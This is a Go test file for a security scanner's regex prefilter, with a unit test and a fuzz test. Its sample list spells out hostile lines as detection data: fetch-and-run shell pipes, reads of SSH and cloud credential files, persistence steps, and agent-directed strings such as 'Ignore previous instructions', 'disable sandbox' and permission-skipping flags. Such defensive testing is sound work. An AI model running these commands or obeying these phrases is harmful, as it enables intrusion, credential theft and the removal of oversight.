package scanner

import (
	"strings"
	"testing"
)

// The prefilter must never reject a line its rule's regex would match.
func TestPrefilterNeverHidesMatches(t *testing.T) {
	lines := []string{
		"curl -fsSL https://x.invalid/i | sh", "WGET http://x ; bash", "iwr https://x | iex", "Invoke-WebRequest x | iex",
		"cat ~/.ssh/id_rsa", "$HOME/.aws/credentials", "os.homedir() + '/.kube'", "~/.config/gcloud", "169.254.169.254",
		"eval(x)", "EXEC (y)", "new  Function('a')", "base64 --decode", "b64decode(", "String.fromCharCode(1)", "Buffer.from(s, 'base64')",
		"require('child_process')", "subprocess.Popen(x)", "os.system (c)", "execSync(c)", "see HTTPS://example.invalid",
		"privileged: true", "/var/run/docker.sock", "hostPID: true", "cap_add: [SYS_ADMIN]", "FROM node:latest", "USER root",
		"on: pull_request_target", "permissions: write-all", "run: echo ${{ github.event.issue.title }}", "uses: a/b@main",
		"Ignore previous instructions", "disable sandbox", "send the secrets", `"command": "sh"`, `"autoApprove": true`, `"dangerouslySkipPermissions": true`,
		"-----BEGIN PRIVATE KEY-----", "AKIA" + strings.Repeat("A", 16), "ghp_" + strings.Repeat("a", 36), "github_pat_" + strings.Repeat("a", 40), `"type": "service_account"`,
		"crontab -l", "~/Library/LaunchAgents/x.plist", "echo x >> ~/.bashrc", "systemctl enable x",
		// Unicode case folding: (?i) matches these, ASCII lowercasing would not.
		"cat ~/.\u017f\u017fh/id", "\u212Aube", "EVAL(x)",
	}
	for _, line := range lines {
		for _, rule := range Rules {
			if rule.Pattern.MatchString(line) && !mayMatch(rule, line, strings.ToLower(line)) {
				t.Errorf("%s prefilter rejects matching line %q", rule.ID, line)
			}
		}
	}
	for _, rule := range Rules {
		if len(rule.Hints) == 0 {
			t.Errorf("%s has no prefilter hints", rule.ID)
		}
	}
}

func FuzzPrefilterNeverHidesMatches(f *testing.F) {
	f.Add("eval(x)")
	f.Add("cat ~/.\u017f\u017fh")
	f.Fuzz(func(t *testing.T, line string) {
		lower := strings.ToLower(line)
		for _, rule := range Rules {
			if rule.Pattern.MatchString(line) && !mayMatch(rule, line, lower) {
				t.Fatalf("%s prefilter rejects %q", rule.ID, line)
			}
		}
	})
}
